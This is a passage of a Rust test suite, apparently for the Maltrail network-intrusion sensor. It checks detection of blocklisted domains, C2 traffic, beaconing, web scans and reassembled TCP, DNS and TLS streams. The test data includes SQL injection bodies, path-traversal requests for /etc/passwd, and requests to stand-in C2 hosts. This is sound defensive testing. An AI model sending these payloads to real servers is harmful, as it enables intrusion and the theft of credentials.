    h.feed_ip(&ipv4(17, "10.0.0.6", "8.8.8.8", &udp(40000, 53, &dns_query("evil.com", 28, 1, 0x0100))), 5);
    assert_eq!(h.trails().len(), 3, "{:?}", h.events());
}

fn dns_tcp(messages: &[&[u8]]) -> Vec<u8> {
    let mut segment = Vec::new();
    for m in messages {
        segment.extend_from_slice(&(m.len() as u16).to_be_bytes());
        segment.extend_from_slice(m);
    }
    ipv4(6, "10.0.0.5", "8.8.8.8", &tcp(40000, 53, 0x18, &segment))
}

/// A pipelined DNS/TCP stream can deliver one whole query followed by the start of the next in
/// one segment. The whole query is still complete and must be checked, and the rest put together
/// when the following segment carries it.
#[test]
fn dns_over_tcp_keeps_a_complete_query_before_a_partial_one() {
    let (evil, second) = (dns_query("evil.com", 1, 1, 0x0100), dns_query("second-evil.com", 1, 1, 0x0100));
    let mut segment = Vec::new();
    segment.extend_from_slice(&(evil.len() as u16).to_be_bytes());
    segment.extend_from_slice(&evil);
    segment.extend_from_slice(&(second.len() as u16).to_be_bytes());
    segment.extend_from_slice(&second[..5]);
    let listed = [("evil.com", MALWARE.0, MALWARE.1), ("second-evil.com", MALWARE.0, MALWARE.1)];
    let mut h = Harness::with_options(&listed, HarnessOptions::quiet());
    let seq = 1000u32;
    h.feed_ip(&ipv4(6, "10.0.0.5", "8.8.8.8", &tcp_seq(40000, 53, 0x18, seq, &segment)), 1);
    assert_eq!(h.trails(), ["evil.com"], "the complete query must not be skipped with the trailing bytes");
    h.feed_ip(&ipv4(6, "10.0.0.5", "8.8.8.8", &tcp_seq(40000, 53, 0x18, seq + segment.len() as u32, &second[5..])), 1);
    assert_eq!(h.trails(), ["evil.com", "second-evil.com"]);
}

#[test]
fn dns_over_tcp_is_checked() {
    let (evil, clean) = (dns_query("evil.com", 1, 1, 0x0100), dns_query("clean.org", 1, 1, 0x0100));

    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&dns_tcp(&[&evil]), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!((events[0].trail.as_str(), events[0].proto.as_str()), ("evil.com", "TCP"));

    // two pipelined queries in one segment: the second is read too
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&dns_tcp(&[&clean, &evil]), 1);
    assert_eq!(h.trails(), vec!["evil.com"]);

    // negative controls: a clean query; a segment that is not whole messages is not guessed at (a
    // length prefix, then the message at the SAME sequence number: no stream to put them in; with
    // consecutive sequence numbers it is reassembled, reassembly_is_additive_for_split_dns_over_tcp)
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&dns_tcp(&[&clean]), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "8.8.8.8", &tcp(40000, 53, 0x18, &(evil.len() as u16).to_be_bytes())), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "8.8.8.8", &tcp(40000, 53, 0x18, &evil)), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

/// Every split of `message` into two segments yields at least the trails the whole message does,
/// and none twice: the whole-message pass adds what a split hid, `emit` drops what the segments
/// already fired (protocols/stream.rs).
fn split_everywhere(make: impl Fn() -> Harness, message: &[u8], packet: impl Fn(u32, &[u8]) -> Vec<u8>) {
    let key = |e: &LoggedEvent| (e.trail.clone(), e.info.clone());
    let mut whole = make();
    whole.feed_ip(&packet(1000, message), 1);
    let want: Vec<_> = whole.events().iter().map(key).collect();
    assert!(!want.is_empty(), "positive control: the whole message must be detected");
    for k in 1..message.len() {
        let mut h = make();
        h.feed_ip(&packet(1000, &message[..k]), 1);
        h.feed_ip(&packet(1000 + k as u32, &message[k..]), 1);
        let got: Vec<_> = h.events().iter().map(key).collect();
        for w in &want {
            assert!(got.contains(w), "split at {k}: {w:?} lost, got {got:?}");
        }
        let mut unique = got.clone();
        unique.sort();
        unique.dedup();
        assert_eq!(unique.len(), got.len(), "split at {k}: a trail fired twice {got:?}");
    }
}

#[test]
fn reassembly_is_additive_for_split_http_requests() {
    let http = |seq: u32, p: &[u8]| ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, seq, p));
    split_everywhere(
        || trails(&[("evil.com/gate.php", MALWARE.0, MALWARE.1), ("evil.com", MALWARE.0, MALWARE.1)]),
        b"GET /gate.php?id=1 HTTP/1.1\r\nHost: evil.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        http,
    );
    // the body only counts once it is all there: Content-Length
    split_everywhere(
        || Harness::with_options(&[], HarnessOptions::heuristics()),
        b"POST /submit HTTP/1.1\r\nHost: postsqli.example\r\nContent-Length: 35\r\n\r\nq=1 UNION ALL SELECT pwd FROM users",
        http,
    );
}

#[test]
fn reassembly_is_additive_for_split_dns_over_tcp() {
    let evil = dns_query("evil.com", 1, 1, 0x0100);
    let message = [&(evil.len() as u16).to_be_bytes()[..], &evil].concat();
    split_everywhere(
        || trails(&[("evil.com", MALWARE.0, MALWARE.1)]),
        &message,
        |seq, p| ipv4(6, "10.0.0.5", "8.8.8.8", &tcp_seq(40000, 53, 0x18, seq, p)),
    );
}

#[test]
fn reassembly_finds_what_no_single_segment_shows() {
    // the URL trail is only whole across the two segments; a gap (a lost segment) gives nothing
    let mut h = trails(&[("evil.com/gate.php", MALWARE.0, MALWARE.1)]);
    let a: &[u8] = b"GET /ga";
    let b: &[u8] = b"te.php HTTP/1.1\r\nHost: evil.com\r\n\r\n";
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 7, a)), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 7 + a.len() as u32, b)), 1);
    assert_eq!(h.trails(), vec!["evil.com/gate.php"]);
    let mut h = trails(&[("evil.com/gate.php", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 7, a)), 1);
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 99, b)), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

/// What a reassembled request adds waits for the same answer its segments' events do: queued
/// apart, it took the NEXT response's status, and every later request on the connection was off by one.
#[test]
fn a_split_requests_events_all_carry_its_own_status() {
    let mut h = Harness::with_options(&[("evil.com", MALWARE.0, MALWARE.1)], HarnessOptions::heuristics());
    let req = |seq: u32, p: &[u8]| ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, seq, p));
    let resp = |p: &[u8]| ipv4(6, "203.0.113.20", "10.0.0.5", &tcp_seq(80, 50000, 0x18, 1, p));
    let a: &[u8] = b"POST /submit HTTP/1.1\r\nHost: evil.com\r\nContent-Length: 35\r\n\r\nq=1 UNION ";
    h.feed_ip(&req(1000, a), 1);
    h.feed_ip(&req(1000 + a.len() as u32, b"ALL SELECT pwd FROM users"), 1);
    h.feed_ip(&resp(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"), 1);
    h.feed_ip(&req(2000, b"GET /ok HTTP/1.1\r\nHost: fine.example\r\n\r\n"), 2);
    h.feed_ip(&resp(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n"), 2);
    let trails = h.trails();
    assert_eq!(trails.len(), 2, "{trails:?}");
    assert!(trails.iter().all(|t| t.ends_with("(HTTP 404)")), "{trails:?}");
}

/// A flow's segments' trails are kept with its own slot: other flows' events cannot push them out
/// (they did, from a 64-entry ring shared by all, and the whole message fired them again).
#[test]
fn a_split_request_fires_its_trail_once_whatever_other_flows_do() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    let a: &[u8] = b"GET /a HTTP/1.1\r\nHost: evil.com\r\nAccept: x";
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 100, a)), 1);
    for i in 0..70u32 {
        // another client's partial requests, each restarting its slot and firing
        let p: &[u8] = b"GET /b HTTP/1.1\r\nHost: evil.com\r\n";
        h.feed_ip(&ipv4(6, "10.0.0.7", "203.0.113.20", &tcp_seq(51000, 80, 0x18, i * 1000, p)), 1);
    }
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 100 + a.len() as u32, b"\r\n\r\n")), 1);
    assert_eq!(h.events().iter().filter(|e| e.src_port == "50000").count(), 1, "{:?}", h.events());
}

/// A request that never completes stops costing other traffic: RST frees its slot, and silence
/// past the TTL does too (it used to stay live for good, +32% on every TCP segment).
#[test]
fn an_abandoned_split_request_is_forgotten() {
    let partial = ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(50000, 80, 0x18, 5, b"GET / HTTP/1.1\r\nHost: x\r\n"));
    let tls = ipv4(6, "10.0.0.9", "203.0.113.9", &tcp_seq(40000, 443, 0x18, 7, &[0x17, 3, 3, 0, 2, 1, 2]));
    let mut h = Harness::new(&[]);
    h.feed_ip(&partial, 1);
    assert!(!h.state.streams.idle(1));
    h.feed_ip(&ipv4(6, "203.0.113.20", "10.0.0.5", &tcp_seq(80, 50000, 0x04, 1, &[])), 2); // the server's RST
    assert!(h.state.streams.idle(2));
    let mut h = Harness::new(&[]);
    h.feed_ip(&partial, 1);
    h.feed_ip(&tls, 60);
    assert!(h.state.streams.idle(60));
}

/// An HTTP request sent FROM port 53 (firewalls pass it for DNS) is examined as HTTP, not
/// dropped as a malformed DNS answer.
#[test]
fn http_from_source_port_53_is_examined() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    let req = b"GET /gate.php HTTP/1.1\r\nHost: evil.com\r\n\r\n";
    h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.20", &tcp_seq(53, 80, 0x18, 1, req)), 1);
    assert_eq!(h.trails(), vec!["evil.com"]);
}

/// A C2 dead for the first SYNs and up later: its event is past the throttle's budget by then, and the
/// "(connected)" is written all the same. Once: the ones after it are no news.
#[test]
fn the_first_answer_of_a_throttled_threat_is_written() {
    let lines = |up: std::ops::Range<u16>| {
        let options =
            HarnessOptions { extra: vec!["EVENT_THROTTLE_MODE summarize".to_string()], ..HarnessOptions::default() };
        let mut h = Harness::with_options(&[("66.66.66.66", "malware (x)", "feed")], options);
        for i in 0..10 {
            let sec = 1000 + 5 * u64::from(i);
            h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(40000 + i, 4444, 0x02, &[])), sec);
            if up.contains(&i) {
                h.feed_ip(&ipv4(6, "66.66.66.66", "10.0.0.5", &tcp(4444, 40000 + i, 0x12, &[])), sec);
            }
            maltrail_sensor::process::release_held(&mut h.state, sec + 4, false);
        }
        h.raw_events().into_iter().map(|e| (e.src_port, e.trail)).collect::<Vec<_>>()
    };
    let line = |port: u16, what: &str| (port.to_string(), format!("66.66.66.66 ({what})"));
    let down = [line(40000, "no answer"), line(40001, "no answer"), line(40002, "no answer")];
    assert_eq!(lines(0..0), down, "still not answering is no news");
    assert_eq!(lines(6..10), [&down[..], &[line(40006, "connected")]].concat());
    assert_eq!(lines(0..10).len(), 3, "nor is being connected once more");
    assert_eq!(lines(0..5).len(), 3, "nor is the server going down");
}

/// Nine attempts turned away and one that worked: the 200 is what matters, and it is the tenth.
#[test]
fn every_new_status_of_a_throttled_attack_is_written() {
    let options =
        HarnessOptions { extra: vec!["EVENT_THROTTLE_MODE summarize".to_string()], ..HarnessOptions::heuristics() };
    let mut h = Harness::with_options(&[], options);
    let statuses = [404, 404, 404, 404, 404, 404, 404, 404, 403, 200, 200, 404];
    for (i, status) in statuses.iter().enumerate() {
        let (sec, port) = (1000 + i as u64, 40000 + i as u16);
        let request =
            http_get(&format!("/download?f=../../../../etc/passwd&n={i}"), Some("site.example"), "Mozilla/5.0");
        h.feed_ip(&ipv4(6, "198.51.100.7", "10.0.0.5", &tcp(port, 80, 0x18, &request)), sec);
        let answer = format!("HTTP/1.1 {status} X\r\n\r\n");
        h.feed_ip(&ipv4(6, "10.0.0.5", "198.51.100.7", &tcp(80, port, 0x18, answer.as_bytes())), sec);
    }
    let seen: Vec<String> = h.raw_events().iter().map(|e| e.trail[e.trail.rfind('(').unwrap()..].to_string()).collect();
    assert_eq!(seen, ["(HTTP 404)", "(HTTP 404)", "(HTTP 404)", "(HTTP 403)", "(HTTP 200)"]);
}

/// The event written for its new status is not in the summary as well, and what is left has the status only
/// when all of it had the same.
#[test]
fn a_summary_has_the_events_that_are_no_line_of_their_own() {
    let summary = |statuses: &[u16]| {
        let options =
            HarnessOptions { extra: vec!["EVENT_THROTTLE_MODE summarize".to_string()], ..HarnessOptions::heuristics() };
        let mut h = Harness::with_options(&[], options);
        for (i, status) in statuses.iter().enumerate() {
            let (sec, port) = (1000 + i as u64 / 100, 40000 + i as u16);
            let request = http_get("/download?f=../../../../etc/passwd", Some("site.example"), "Mozilla/5.0");
            h.feed_ip(&ipv4(6, "198.51.100.7", "10.0.0.5", &tcp(port, 80, 0x18, &request)), sec);
            if *status > 0 {
                let answer = format!("HTTP/1.1 {status} X\r\n\r\n");
                h.feed_ip(&ipv4(6, "10.0.0.5", "198.51.100.7", &tcp(80, port, 0x18, answer.as_bytes())), sec);
            }
        }
        maltrail_sensor::process::release_held(&mut h.state, 1050, false);
        let before = h.raw_events().len();
        h.state.sink.flush_throttled_all();
        let events = h.raw_events();
        assert_eq!(before, 3 + usize::from(statuses.contains(&200)), "{events:?}");
        assert!(events.len() <= before + 1);
        events.get(before).map(|e| {
            let status = e.trail.rfind(" (HTTP ").map_or("", |at| &e.trail[at + 1..]);
            (e.src_port.clone(), status.to_string(), e.info.rsplit_once(" (+").map_or("", |(_, n)| n).to_string())
        })
    };
    let is = |ports: &str, status: &str, more: &str| Some((ports.to_string(), status.to_string(), more.to_string()));
    assert_eq!(summary(&[404, 404, 404, 200]), None, "the 200 is a line, and there is nothing else");
    assert_eq!(summary(&[404, 404, 404, 404, 200, 404]), is("40003,40005", "(HTTP 404)", ""));
    assert_eq!(summary(&[404, 404, 404, 404, 0, 404]), is("40003,40004,40005", "", ""), "one was not seen");
    assert_eq!(summary(&[404, 404, 404, 404, 200, 200]), is("40003,40005", "", ""), "they differ");

    // More than the summary lists one by one.
    let ports = |events: Option<(String, String, String)>| {
        events.map(|(ports, status, more)| (ports.split(',').count(), status, more))
    };
    let mut flood = vec![404; 1503];
    let all = ports(summary(&flood)).unwrap();
    assert_eq!(all.1, "(HTTP 404)");
    let more = |n: &str| n.split(' ').next().unwrap().parse::<usize>().unwrap();
    assert_eq!(all.0 + more(&all.2), 1500);
    flood[1200] = 200;
    let rest = ports(summary(&flood)).unwrap();
    assert_eq!((rest.0 + more(&rest.2), rest.1.as_str()), (1499, "(HTTP 404)"));
    flood[1201] = 0;
    assert_eq!(ports(summary(&flood)).unwrap().1, "", "one of the many was not seen");
}

/// Throttled events never fill the table of held ones, nor one connection's queue.
#[test]
fn throttled_events_do_not_fill_the_held_table() {
    let options =
        HarnessOptions { extra: vec!["EVENT_THROTTLE_MODE summarize".to_string()], ..HarnessOptions::default() };
    let mut h = Harness::with_options(
        &[("66.66.66.66", "malware (x)", "feed"), ("77.77.77.77", "malware (y)", "feed")],
        options,
    );
    for port in 1..=6000u16 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(port, 4444, 0x02, &[])), 1000);
    }
    h.feed_ip(&ipv4(6, "10.0.0.5", "77.77.77.77", &tcp(40000, 4444, 0x02, &[])), 1000);
    h.feed_ip(&ipv4(6, "77.77.77.77", "10.0.0.5", &tcp(4444, 40000, 0x12, &[])), 1000);
    maltrail_sensor::process::release_held(&mut h.state, 1002, false);
    assert_eq!(h.raw_events().last().map(|e| e.trail.clone()).as_deref(), Some("77.77.77.77 (connected)"));
    assert_eq!(h.state.shared.held.len(), maltrail_sensor::state::HELD_MAX / 2);

    h.flush();
    for sec in 2000..2100u64 {
        h.feed_ip(&ipv4(6, "10.0.0.5", "77.77.77.77", &tcp(40000, 4444, 0x02, &[])), sec);
    }
    let conn = (
        maltrail_sensor::addr::parse_canonical_ip("10.0.0.5").unwrap(),
        40000,
        maltrail_sensor::addr::parse_canonical_ip("77.77.77.77").unwrap(),
        4444,
    );
    assert_eq!(h.state.shared.held.take(&conn, true, |_| true).len(), 16, "one connection repeated");
}

/// The sensor stops (or the pcap ends) right after the question: it did not see that nobody answered.
#[test]
fn a_wait_cut_short_by_the_stop_is_not_no_answer() {
    let stopped_at = |sec: u64| {
        let mut h = Harness::new(&[("66.66.66.66", "malware (x)", "feed"), ("evil.com", "malware (y)", "feed")]);
        h.feed_ip(&ipv4(17, "10.0.0.5", "192.0.2.53", &udp(40000, 53, &dns_query("evil.com", 1, 1, 0x0100))), 1000);
        h.feed_ip(&answer("evil.com", 0, &[[203, 0, 113, 9]]), 1000);
        h.feed_ip(&ipv4(6, "198.51.100.7", "10.0.0.5", &tcp(443, 40001, 0x12, &[])), 1000);
        h.feed_ip(&ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(40000, 4444, 0x02, &[])), 1001);
        maltrail_sensor::process::release_held(&mut h.state, sec, true);
        h.raw_events().into_iter().map(|e| e.trail).collect::<Vec<_>>()
    };
    assert_eq!(stopped_at(1001), ["evil.com (resolved 203.0.113.9)", "66.66.66.66"]);
    assert_eq!(
        stopped_at(1100),
        ["evil.com (resolved 203.0.113.9, no connection)", "66.66.66.66 (no answer)"],
        "the whole wait"
    );
}

/// Port 53 is what firewalls let out. What goes there and is no question we look up is matched by address,
/// as on any other port; a question that is looked up names the server in its own event, once.
#[test]
fn a_listed_address_on_port_53_is_reported_whatever_it_is_sent() {
    let events = |src: &str, dst: &str, ports: (u16, u16), payload: &[u8]| {
        let listed = [("203.0.113.9", "malware (x)", "feed"), ("45.83.64.1", "known attacker", "feed")];
        let mut h = Harness::new(&listed);
        h.feed_ip(&ipv4(17, src, dst, &udp(ports.0, ports.1, payload)), 1000);
        h.events().into_iter().map(|e| (e.trail, e.info)).collect::<Vec<_>>()
    };
    let hit = |trail: &str| vec![(trail.to_string(), "malware (x)".to_string())];
    let out = |payload: &[u8]| events("10.0.0.5", "203.0.113.9", (40000, 53), payload);
    let question = |name: &str, qtype: u16| dns_query(name, qtype, 1, 0x0100);
    assert_eq!(out(b"\x01\x02beacon"), hit("203.0.113.9"), "not DNS");
    assert_eq!(out(&[0x99; 200]), hit("203.0.113.9"), "not DNS, with a header's length");
    assert_eq!(out(&question("9.113.0.203.in-addr.arpa", 12)), hit("203.0.113.9"), "a reverse lookup");
    assert_eq!(out(&question("foo.local", 1)), hit("203.0.113.9"));
    assert_eq!(out(&question("foo.com", 12)), hit("203.0.113.9"), "PTR of a name");
    assert_eq!(out(&dns_query("version.bind", 16, 3, 0x0100)), hit("203.0.113.9"), "class CH");
    assert_eq!(out(&question("foo.com", 1)), hit("203.0.113.9 (foo.com)"), "as ever");
    assert_eq!(events("10.0.0.5", "203.0.113.9", (53, 40000), b"beacon"), hit("203.0.113.9"), "from port 53");
    // the other side of it, and what a listing does not say on any port
    let probe = events("45.83.64.1", "10.0.0.5", (40000, 53), b"probe");
    assert_eq!(probe, [("45.83.64.1".to_string(), "known attacker".to_string())]);
    assert!(events("203.0.113.9", "10.0.0.5", (53, 40000), &answer("foo.com", 0, &[[1, 1, 1, 1]])[28..]).is_empty());
    assert!(out(&question("foo.com", 1)).len() == 1 && events("10.0.0.5", "192.0.2.1", (1, 53), b"x").is_empty());
}

/// A C2 heard once before our host was (a sensor started in the middle of it): what our host goes on sending
/// is no answer after a few minutes. For malware only: an old list hit is no reason to report a DHT node.
#[test]
fn a_malware_peer_that_spoke_first_is_not_hidden_for_good() {
    let after = |info: &str, secs: &[u64]| {
        let mut h = Harness::new(&[("203.0.113.9", info, "feed")]);
        h.feed_ip(&ipv4(17, "203.0.113.9", "10.0.0.5", &udp(16464, 5000, b"theirs")), 1000);
        for (i, sec) in secs.iter().enumerate() {
            h.feed_ip(&ipv4(17, "10.0.0.5", "203.0.113.9", &udp(5000, 16464, &[i as u8; 9])), 1000 + sec);
        }
        h.events().iter().filter(|e| e.src_ip == "10.0.0.5").count()
    };
    assert_eq!(after("malware (x)", &[1, 60, 120]), 0, "answers");
    assert_eq!(after("malware (x)", &[1, 60, 120, 600, 1200]), 2);
    assert_eq!(after("bad reputation", &[1, 600, 1200]), 0);
}

/// A listed C2 name on an address listed for scanning: the address alone was reported, as LOW.
#[test]
fn a_request_to_two_listings_is_reported_as_the_graver() {
    let event = |address: &str, name: &str| {
        let listed = [("203.0.113.9", address, "feed"), ("evil.example", name, "feed")];
        let mut h = Harness::with_options(&listed, HarnessOptions::heuristics());
        let request = http_get("/", Some("www.evil.example:8080"), "Mozilla/5.0");
        h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.9", &tcp(40000, 8080, 0x18, &request)), 1000);
        let events = h.events();
        assert_eq!(events.len(), 1, "{events:?}");
        (events[0].trail_type.clone(), events[0].trail.clone())
    };
    let named = ("DNS".to_string(), "(www).evil.example".to_string());
    let address = ("IP".to_string(), "203.0.113.9 (www.evil.example)".to_string());
    assert_eq!(event("mass scanner", "emotet (malware)"), named);
    assert_eq!(event("emotet (malware)", "mass scanner"), address);
    assert_eq!(event("emotet (malware)", "emotet (malware)"), address, "as ever");
}

/// A tracker is asked for one path, with another query each time.
#[test]
fn one_path_with_many_queries_is_no_web_scan() {
    let scans = |path: &dyn Fn(usize) -> String| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for i in 0..40 {
            let request = http_get(&path(i), Some("tracker.example"), "Mozilla/5.0");
            let sec = 1000 + i as u64 / 4;
            h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.9", &tcp(40000 + i as u16, 80, 0x18, &request)), sec);
        }
        h.feed_ip(&ipv4(17, "10.0.0.5", "192.0.2.3", &udp(1, 2, b"flush")), 1020);
        h.events().iter().filter(|e| e.info.contains("web scanning")).count()
    };
    assert_eq!(scans(&|i| format!("/announce.php?info_hash={i}")), 0);
    assert_eq!(scans(&|i| format!("/?info_hash={i}")), 0);
    assert_eq!(scans(&|i| format!("/page{i}.php?x=1")), 1);
}

/// A browser's push service is polled like a C2, but its name is whitelisted.
#[test]
fn a_timer_to_a_whitelisted_name_is_not_a_beacon() {
    let path = std::env::temp_dir().join(format!("mt-beacon-name-{}", std::process::id()));
    std::fs::write(&path, "mozilla.org\n").expect("write user whitelist");
    let beacons = |name: &str| {
        let extra = vec![format!("USER_WHITELIST {}", path.display())];
        let mut h = Harness::with_options(&[], HarnessOptions { extra, ..HarnessOptions::heuristics() });
        h.feed_ip(&answer(name, 0, &[[93, 184, 216, 34]]), 999);
        for i in 0..12u64 {
            h.feed_ip(&ipv4(6, "10.0.0.5", "93.184.216.34", &tcp(50000, 443, 0x02, b"")), 1000 + 60 * i);
        }
        h.events().len()
    };
    assert_eq!((beacons("push.mozilla.org"), beacons("timer.org")), (0, 1));
    let _ = std::fs::remove_file(&path);
}

/// The first peers of a BitTorrent client just started had their eight gaps before eight others had four.
/// Eight services polled on 443 are no swarm: an implant beside them is seen.
#[test]
fn a_swarm_is_known_by_its_high_ports_from_the_start() {
    let beacons = |port: u16| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        // one peer every 60 s from the start, another seven that join when it is nearly judged
        for i in 0..12u64 {
            let peers = if i < 5 { 1..=1u8 } else { 1..=8 };
            for peer in peers {
                let syn = tcp(51413, port + u16::from(peer), 0x02, b"");
                let sec = 1000 + 60 * i + u64::from(peer);
                h.feed_ip(&ipv4(6, "192.168.0.240", &format!("91.54.121.{peer}"), &syn), sec);
            }
        }
        h.events().iter().filter(|e| e.info.contains("beaconing")).count()
    };
    assert_eq!(beacons(50000), 0);
    assert_eq!(beacons(440), 1);
}

#[test]
fn virustotal_is_no_virus() {
    let hits = |ua: &str| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        let request = http_get("/", Some("site.example"), ua);
        h.feed_ip(&ipv4(6, "34.116.39.160", "192.168.0.200", &tcp(40000, 80, 0x18, &request)), 1000);
        h.events().len()
    };
    let app = |id: &str| format!("Mozilla/5.0 AppEngine-Google; (+http://code.google.com/appengine; appid: s~{id})");
    assert_eq!((hits(&app("virustotalcloud")), hits(&app("somevirus"))), (0, 1));
}

/// Tools that hide the SNI send the first byte alone, or cut the hello into many small records.
#[test]
fn a_client_hello_in_pieces_is_put_together() {
    let hello = maltrail_sensor::protocols::tls::build_client_hello("tls-evil.org", true);
    let sent = |segments: &[&[u8]]| {
        let mut h = Harness::with_options(&[("tls-evil.org", MALWARE.0, "(static)")], HarnessOptions::heuristics());
        let mut seq = 1000;
        for segment in segments {
            h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.30", &tcp_seq(50400, 443, 0x18, seq, segment)), 1);
            seq += segment.len() as u32;
        }
        h.trails()
    };
    for cut in 1..hello.len() {
        assert_eq!(sent(&[&hello[..cut], &hello[cut..]]), ["tls-evil.org"], "cut at {cut}");
    }
    let bytes: Vec<&[u8]> = hello.chunks(1).collect();
    assert_eq!(sent(&bytes), ["tls-evil.org"], "a byte at a time");

    for size in [1, 3, 7, 60] {
        let records: Vec<u8> =
            hello[5..].chunks(size).flat_map(|part| [&[0x16, 3, 1, 0, part.len() as u8][..], part].concat()).collect();
        assert_eq!(sent(&[&records]), ["tls-evil.org"], "records of {size} in one segment");
        let segments: Vec<&[u8]> = records.chunks(90).collect();
        assert_eq!(sent(&segments), ["tls-evil.org"], "records of {size} over segments");
    }
    // not a ClientHello: the server's side, and an upload that only starts like one
    assert_eq!(sent(&[&[0x16], &[3, 3, 0, 4, 2, 0, 0, 0], &hello]), ["tls-evil.org"], "the slot was given up");
}

/// What a request to a listed name or URL must not get away with: servers take all of these.
#[test]
fn a_request_spelled_another_way_is_still_matched() {
    let hits = |port: u16, request: &str| {
        let list = [
            ("evil.org", MALWARE.0, MALWARE.1),
            ("files.net/gate.php", MALWARE.0, MALWARE.1),
            ("203.0.113.9:8080/x.sh", MALWARE.0, MALWARE.1),
        ];
        let mut h = trails(&list);
        h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.9", &tcp(40000, port, 0x18, request.as_bytes())), 1);
        h.trails()
    };
    let name = vec!["evil.org"];
    for request in [
        "GET / HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        "GET / HTTP/1.1\r\nHost: evil.org.\r\n\r\n",
        "GET / HTTP/1.1\r\nHost: evil.org.:80\r\n\r\n",
        "GET / HTTP/1.1\nHost: evil.org\n\n",
        "GET  / HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        "GET /?q=a b HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        "GET / HTTP/1.1\r\nHost: fine.org\r\n\r\nGET / HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        "POST / HTTP/1.1\r\nHost: fine.org\r\nContent-Length: 2\r\n\r\nabGET / HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        // the name is in it twice, the event was too
        "CONNECT evil.org:443 HTTP/1.1\r\nHost: evil.org:443\r\n\r\n",
        "GET http://evil.org/ HTTP/1.1\r\nHost: evil.org\r\n\r\n",
        "CONNECT evil.org:443 HTTP/1.1\r\nHost: fine.org\r\n\r\n",
    ] {
        assert_eq!(hits(8080, request), name, "{request}");
    }
    for (host, trail) in [("files.net", "files.net/gate.php"), ("files.net:8080", "files.net/gate.php")] {
        let request = format!("GET /gate.php HTTP/1.1\r\nHost: {host}\r\n\r\n");
        assert_eq!(hits(8080, &request), [trail], "{request}");
    }
    assert_eq!(hits(8080, "GET http://files.net./gate.php HTTP/1.1\r\n\r\n"), ["files.net/gate.php"]);
    assert_eq!(hits(8080, "GET /x.sh HTTP/1.0\r\n\r\n"), ["203.0.113.9:8080/x.sh"]);
    assert_eq!(hits(8081, "GET /x.sh HTTP/1.0\r\n\r\n"), Vec::<String>::new());
}

/// The H of "HTTP/1.1" alone in a segment looked like the start of a HEAD.
#[test]
fn a_request_sent_a_byte_at_a_time_is_matched() {
    let list = [("files.net/gate.php", MALWARE.0, MALWARE.1)];
    for request in ["GET /gate.php HTTP/1.1\r\nHost: files.net\r\n\r\n", "GET /gate.php HTTP/1.1\nHost: files.net\n\n"]
    {
        let mut h = trails(&list);
        for (i, byte) in request.bytes().enumerate() {
            let segment = tcp_seq(40000, 80, 0x18, 100 + i as u32, &[byte]);
            h.feed_ip(&ipv4(6, "10.0.0.5", "203.0.113.9", &segment), 1);
        }
        assert_eq!(h.trails(), ["files.net/gate.php"], "{request}");
    }
}

/// An HTTPS record (what browsers ask for beside A and AAAA) can name another host, like a CNAME.
#[test]
fn a_listed_target_of_an_https_record_is_reported() {
    let trail = |priority: u8, target: &[u8]| {
        let mut h = trails(&[("evil-cname.com", MALWARE.0, MALWARE.1)]);
        let mut dns = dns_query("innocent.org", 65, 1, 0x8180);
        dns[7] = 1;
        dns.extend_from_slice(&[0xc0, 0x0c, 0, 65, 0, 1, 0, 0, 0, 60, 0, 2 + target.len() as u8, 0, priority]);
        dns.extend_from_slice(target);
        h.feed_ip(&ipv4(17, "192.0.2.53", "10.0.0.5", &udp(53, 40000, &dns)), 1);
        h.events().into_iter().map(|e| (e.src_ip, e.trail)).collect::<Vec<_>>()
    };
    let want = [("10.0.0.5".to_string(), "evil-cname.com (innocent.org)".to_string())];
    assert_eq!(trail(0, b"\x0aevil-cname\x03com\x00"), want);
    assert_eq!(trail(1, b"\x0aevil-cname\x03com\x00"), want);
    assert_eq!(trail(1, b"\x00"), []);
}

/// GitHub, Apple and the CDNs have whitelisted addresses. What is listed there by name was silent over HTTP.
#[test]
